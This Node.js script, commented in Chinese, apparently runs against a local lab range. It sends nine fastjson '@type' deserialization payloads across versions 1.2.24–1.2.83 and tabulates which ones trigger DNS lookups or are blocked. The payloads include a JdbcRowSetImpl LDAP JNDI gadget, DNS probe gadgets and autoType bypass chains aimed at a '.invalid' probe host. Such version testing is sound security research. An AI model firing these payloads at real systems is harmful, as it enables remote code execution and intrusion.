// DNSLog payload 版本差异实测
// 判据：payload 是否触发 DNS 解析尝试
//   - "autoType is not support" / "not support autoType" → 该版本不适用
//   - "UnknownHostException: <probe host>" / 连接错误含 host → DNS 已触发 ✅
// 用 .invalid 顶级域（保证不解析），只看有没有发起查询。
const BASE = process.env.BASE_URL || 'http://127.0.0.1:7080';
const PROBE = 'probe' + Date.now().toString(36) + '.dnslog.invalid';

const CANDIDATES = [
  ['JdbcRowSetImpl(LDAP)', `{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://${PROBE}/x","autoCommit":true}`],
  ['Inet4Address', `{"@type":"java.net.Inet4Address","val":"${PROBE}"}`],
  ['InetAddress', `{"@type":"java.net.InetAddress","val":"${PROBE}"}`],
  ['InetSocketAddress', `{"@type":"java.net.InetSocketAddress","address":{"@type":"java.net.InetAddress","val":"${PROBE}"}}`],
  ['URL', `{"@type":"java.net.URL","val":"http://${PROBE}/"}`],
  ['URLReader(nashorn)', `{"@type":"jdk.nashorn.api.scripting.URLReader","url":"http://${PROBE}/"}`],
  ['BOMInputStream+URLReader', `{"x":{"@type":"java.lang.AutoCloseable","@type":"org.apache.commons.io.input.BOMInputStream","delegate":{"@type":"org.apache.commons.io.input.ReaderInputStream","reader":{"@type":"jdk.nashorn.api.scripting.URLReader","url":"http://${PROBE}/"},"charsetName":"UTF-8","bufferSize":1024},"boms":[{"@type":"org.apache.commons.io.ByteOrderMark","charsetName":"UTF-8","bytes":[70]}]}}`],
  ['AutoCloseable(探测型)', `{"@type":"java.lang.AutoCloseable","@type":"java.io.ByteArrayOutputStream"}`],
  ['Throwable(1.2.80绕过)', `{"@type":"java.lang.Exception","@type":"com.alibaba.fastjson.JSONException","x":{"@type":"java.net.Inet4Address","val":"${PROBE}"}}`],
];

function classify(text) {
  const t = text || '';
  if (/autoType is not support|not support autoType|autoType not support/i.test(t)) return 'BLOCKED(blacklist)';
  if (/safeMode|safe mode/i.test(t)) return 'BLOCKED(safeMode)';
  if (/UnknownHostException|UnresolvedAddress|Connection refused|ConnectException|NoRouteToHost|connect timed out|Read timed out/i.test(t)) return 'DNS-TRIGGERED';
  if (/default constructor not found|create instance error|instantiate/i.test(t)) return 'INSTANTIATED(no-dns)';
  if (/"success":true/.test(t)) return 'PARSED-OK';
  return 'OTHER';
}

async function req(method, path, body) {
  const r = await fetch(BASE + path, {
    method,
    headers: { 'Content-Type': 'application/json' },
    body: body === undefined ? undefined : JSON.stringify(body),
  });
  return r.json();
}

async function switchTo(fj, cio, my) {
  const before = await req('GET', '/api/range/version');
  await req('POST', '/api/runtime/switch', { javaId: 'jdk8', fastjsonVersion: fj, commonsIoVersion: cio, mysqlVersion: my });
  const deadline = Date.now() + 150000;
  while (Date.now() < deadline) {
    try {
      const v = await req('GET', '/api/range/version');
      if (v.fastjsonVersion === fj && v.pid !== before.pid) return v;
    } catch (_) { /* restarting */ }
    await new Promise(r => setTimeout(r, 250));
  }
  throw new Error('switch timeout to ' + fj);
}

async function runPoc(payload) {
  const r = await req('POST', '/api/poc/run', { scenarioId: 'expert', endpoint: '/api/parse', payload });
  return r.parseResult || r.output || JSON.stringify(r);
}

(async () => {
  const versions = process.env.VERSIONS ? process.env.VERSIONS.split(',') : ['1.2.24', '1.2.47', '1.2.68', '1.2.80', '1.2.83'];
  const results = {};
  for (const fj of versions) {
    await switchTo(fj, '2.6', '5.1.47');
    const row = {};
    for (const [name, payload] of CANDIDATES) {
      let out;
      try { out = await runPoc(payload); } catch (e) { out = 'ERR ' + e.message; }
      row[name] = classify(out);
      row['__raw_' + name] = out.replace(/\s+/g, ' ').slice(0, 220);
    }
    results[fj] = row;
    console.log('=== fastjson ' + fj + ' ===');
    for (const [name] of CANDIDATES) console.log('  ' + name.padEnd(26) + ' ' + row[name]);
  }
  console.log('\n\n### MATRIX ###');
  const names = CANDIDATES.map(c => c[0]);
  console.log('payload'.padEnd(28) + versions.map(v => v.padEnd(18)).join(''));
  for (const n of names) {
    console.log(n.padEnd(28) + versions.map(v => (results[v][n] || '').padEnd(18)).join(''));
  }
  if (process.env.DUMP_RAW) {
    console.log('\n### RAW ###');
    for (const v of versions) for (const n of names) console.log(v + ' | ' + n + ' | ' + results[v]['__raw_' + n]);
  }
})();
